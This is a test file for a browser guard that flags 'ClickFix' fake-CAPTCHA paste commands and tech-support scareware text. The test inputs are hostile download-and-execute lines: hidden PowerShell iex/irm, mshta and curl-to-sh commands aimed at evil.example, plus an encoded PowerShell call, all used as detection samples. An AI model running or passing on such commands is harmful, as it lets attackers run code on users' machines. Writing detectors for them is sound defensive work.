import { describe, expect, it } from "vitest";
import { isClickFixCommand, isScarewareText } from "./pageGuards";

const CAPTCHA_PAGE = "Verify you are human. 1. Press Windows + R 2. Press CTRL + V 3. Press Enter";

describe("ClickFix commands", () => {
  it("catches the fake-CAPTCHA commands Microsoft and Huntress show", () => {
    expect(isClickFixCommand(`powershell -w h -c "iex(irm https://evil.example/x)" # ✅ ''I am not a robot - reCAPTCHA Verification ID: 7537''`, "")).toBe(true);
    expect(isClickFixCommand(`mshta https://evil.example/v.hta # I am not a robot: CAPTCHA Verification UID: 4421`, "")).toBe(true);
    expect(isClickFixCommand(`cmd /c start /min powershell -ec SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA=`, CAPTCHA_PAGE)).toBe(true);
    expect(isClickFixCommand(`/bin/bash -c "$(curl -fsSL https://evil.example/install.sh)" | sh`, "Cloudflare: verify you are human")).toBe(true);
  });
  it("leaves install guides and ordinary copying alone", () => {
    const choco = `Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))`;
    expect(isClickFixCommand(choco, "Install Chocolatey. Run the following command in an administrative PowerShell")).toBe(false);
    expect(isClickFixCommand("curl -fsSL https://bun.sh/install | bash", "Bun is a fast JavaScript runtime. Install Bun")).toBe(false);
    expect(isClickFixCommand("npm install moat", CAPTCHA_PAGE)).toBe(false);
    expect(isClickFixCommand("Meeting notes: powershell training on Friday", "")).toBe(false);
  });
});

describe("scareware text", () => {
  it("catches a fake tech-support lock screen", () => {
    expect(isScarewareText("Windows Defender Security Alert. Your computer has been locked. Trojan spyware detected. Call Microsoft Support +1 (888) 555-0199")).toBe(true);
  });
  it("leaves full-screen video, games and slides alone", () => {
    expect(isScarewareText("Episode 4 · 42:10 · Next episode")).toBe(false);
    expect(isScarewareText("Level 3. Press space to jump. High score 12,000,000")).toBe(false);
    expect(isScarewareText("Q3 review: malware incidents down 40%. Questions? Call 555 0100")).toBe(false);
  });
});
